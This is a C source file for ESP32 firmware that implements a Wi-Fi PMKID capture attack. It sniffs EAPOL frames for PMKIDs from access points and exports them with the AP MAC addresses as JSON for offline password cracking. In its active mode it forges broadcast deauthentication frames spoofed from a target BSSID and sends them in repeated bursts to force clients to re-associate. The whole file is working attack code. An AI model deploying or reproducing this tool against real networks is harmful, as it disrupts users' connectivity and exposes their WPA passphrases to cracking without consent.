#include "pmkid_capture.h"
#include "esp_log.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "sniffer_mux.h"
#include "wifi_manager.h"
#include <stdio.h>
#include <string.h>

static const char *TAG = "pmkid";

typedef struct {
  uint8_t mac[6]; // AP MAC
  uint8_t pmkid[16];
} pmkid_entry_t;

#define MAX_PMKIDS 32
static pmkid_entry_t s_pmkids[MAX_PMKIDS];
static int s_pmkid_count = 0;
static volatile bool s_running = false;

/* Active-solicitation state */
static uint8_t s_target_bssid[6] = {0};
static bool s_has_target = false;
static uint8_t s_channel = 0;
static TaskHandle_t s_task = NULL;

/* Deauth frame used to knock the target AP's clients off so they re-associate
 * (which makes the AP emit an EAPOL M1 carrying the PMKID). */
static uint8_t s_deauth_frame[] = {
    0xC0, 0x00,                         /* Frame Control: deauth */
    0x00, 0x00,                         /* Duration */
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, /* Dest: broadcast */
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, /* Source: target BSSID */
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, /* BSSID: target BSSID */
    0x00, 0x00,                         /* Sequence */
    0x01, 0x00,                         /* Reason: unspecified */
};

/* Very naive EAPOL parser looking for PMKID KDE signature */
static void parse_eapol(const uint8_t *payload, size_t len) {
  if (len < 60)
    return;

  // Check Frame Control for Data (Type 2)
  uint8_t fc0 = payload[0];
  if ((fc0 & 0x0C) != 0x08)
    return; // Not a data frame

  // Subtype
  uint8_t subtype = (fc0 >> 4) & 0x0F;
  size_t mac_hdr_len = (subtype & 0x08) ? 26 : 24; // QoS Data is +2
  if (len < mac_hdr_len + 8)
    return;

  // Check LLC header for EAPOL (AA AA 03 00 00 00 88 8E)
  const uint8_t *llc = payload + mac_hdr_len;
  if (llc[0] != 0xAA || llc[1] != 0xAA || llc[2] != 0x03 || llc[6] != 0x88 ||
      llc[7] != 0x8E) {
    return;
  }

  // Check EAPOL Type
  const uint8_t *eapol = llc + 8;
  if (eapol[1] != 3)
    return; // 3 = EAPOL-Key

  // Scan payload for PMKID KDE: 0xDD 0x14 0x00 0x0F 0xAC 0x04
  for (size_t i = mac_hdr_len + 8; i < len - 22; i++) {
    if (payload[i] == 0xDD && payload[i + 1] == 0x14 &&
        payload[i + 2] == 0x00 && payload[i + 3] == 0x0F &&
        payload[i + 4] == 0xAC && payload[i + 5] == 0x04) {

      // Found PMKID!
      uint8_t ap_mac[6];
      memcpy(ap_mac, payload + 10, 6); // Address 2 (transmitter)

      // Save PMKID
      bool exists = false;
      for (int k = 0; k < s_pmkid_count; k++) {
        if (memcmp(s_pmkids[k].mac, ap_mac, 6) == 0) {
          exists = true;
          break;
        }
      }
      if (!exists && s_pmkid_count < MAX_PMKIDS) {
        memcpy(s_pmkids[s_pmkid_count].mac, ap_mac, 6);
        memcpy(s_pmkids[s_pmkid_count].pmkid, payload + i + 6, 16);
        s_pmkid_count++;
        ESP_LOGI(
            TAG, "Captured new PMKID from AP %02x:%02x:%02x:%02x:%02x:%02x",
            ap_mac[0], ap_mac[1], ap_mac[2], ap_mac[3], ap_mac[4], ap_mac[5]);
      }
      break;
    }
  }
}

static void sniffer_cb(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (!s_running || type != WIFI_PKT_DATA)
    return;
  wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t *)buf;
  parse_eapol(pkt->payload, pkt->rx_ctrl.sig_len);
}

static void pmkid_task(void *pvParam) {
  if (s_channel > 0) {
    esp_wifi_set_channel(s_channel, WIFI_SECOND_CHAN_NONE);
    ESP_LOGI(TAG, "PMKID parked on channel %d", s_channel);
  }

  if (s_has_target) {
    memcpy(s_deauth_frame + 10, s_target_bssid, 6); /* Source */
    memcpy(s_deauth_frame + 16, s_target_bssid, 6); /* BSSID */
  }

  while (s_running) {
    if (s_has_target) {
      /* Burst a few deauths to force client re-association → EAPOL M1 */
      for (int i = 0; i < 5 && s_running; i++) {
        esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, s_deauth_frame,
                                          sizeof(s_deauth_frame), false);
        if (err != ESP_OK) {
          esp_wifi_80211_tx(WIFI_IF_STA, s_deauth_frame,
                            sizeof(s_deauth_frame), false);
        }
        vTaskDelay(pdMS_TO_TICKS(10));
      }
    }
    /* Wait between solicitation rounds while the sniffer collects EAPOL */
    for (int d = 0; d < 15 && s_running; d++) {
      vTaskDelay(pdMS_TO_TICKS(100));
    }
  }

  if (s_channel > 0) {
    wifi_manager_restore_ap_channel();
  }
  s_task = NULL;
  vTaskDelete(NULL);
}

esp_err_t pmkid_capture_start(const uint8_t *target_bssid, uint8_t channel) {
  if (s_running)
    return ESP_OK;

  s_has_target = false;
  memset(s_target_bssid, 0, 6);
  if (target_bssid != NULL) {
    uint8_t zero[6] = {0};
    if (memcmp(target_bssid, zero, 6) != 0) {
      memcpy(s_target_bssid, target_bssid, 6);
      s_has_target = true;
    }
  }
  s_channel = channel;

  esp_err_t err = sniffer_mux_register(sniffer_cb);
  if (err != ESP_OK) {
    return err;
  }
  s_running = true;

  if (xTaskCreate(pmkid_task, "pmkid", 4096, NULL, 5, &s_task) != pdPASS) {
    s_running = false;
    sniffer_mux_unregister(sniffer_cb);
    return ESP_FAIL;
  }

  ESP_LOGI(TAG, "PMKID Capture started (%s, channel %d)",
           s_has_target ? "active" : "passive", s_channel);
  return ESP_OK;
}

esp_err_t pmkid_capture_stop(void) {
  if (!s_running)
    return ESP_OK;
  s_running = false;
  /* Let the task observe the flag, send no more frames, and exit */
  for (int i = 0; i < 30 && s_task != NULL; i++) {
    vTaskDelay(pdMS_TO_TICKS(100));
  }
  sniffer_mux_unregister(sniffer_cb);
  ESP_LOGI(TAG, "PMKID Capture stopped");
  return ESP_OK;
}

bool pmkid_capture_is_running(void) { return s_running; }

cJSON *pmkid_capture_get_results(void) {
  cJSON *arr = cJSON_CreateArray();
  for (int i = 0; i < s_pmkid_count; i++) {
    cJSON *obj = cJSON_CreateObject();
    char mac_str[18], pmkid_str[33];
    snprintf(mac_str, sizeof(mac_str), "%02X:%02X:%02X:%02X:%02X:%02X",
             s_pmkids[i].mac[0], s_pmkids[i].mac[1], s_pmkids[i].mac[2],
             s_pmkids[i].mac[3], s_pmkids[i].mac[4], s_pmkids[i].mac[5]);

    for (int j = 0; j < 16; j++)
      sprintf(&pmkid_str[j * 2], "%02X", s_pmkids[i].pmkid[j]);

    cJSON_AddStringToObject(obj, "bssid", mac_str);
    cJSON_AddStringToObject(obj, "pmkid", pmkid_str);
    cJSON_AddItemToArray(arr, obj);
  }
  return arr;
}
void pmkid_capture_clear(void) { s_pmkid_count = 0; }
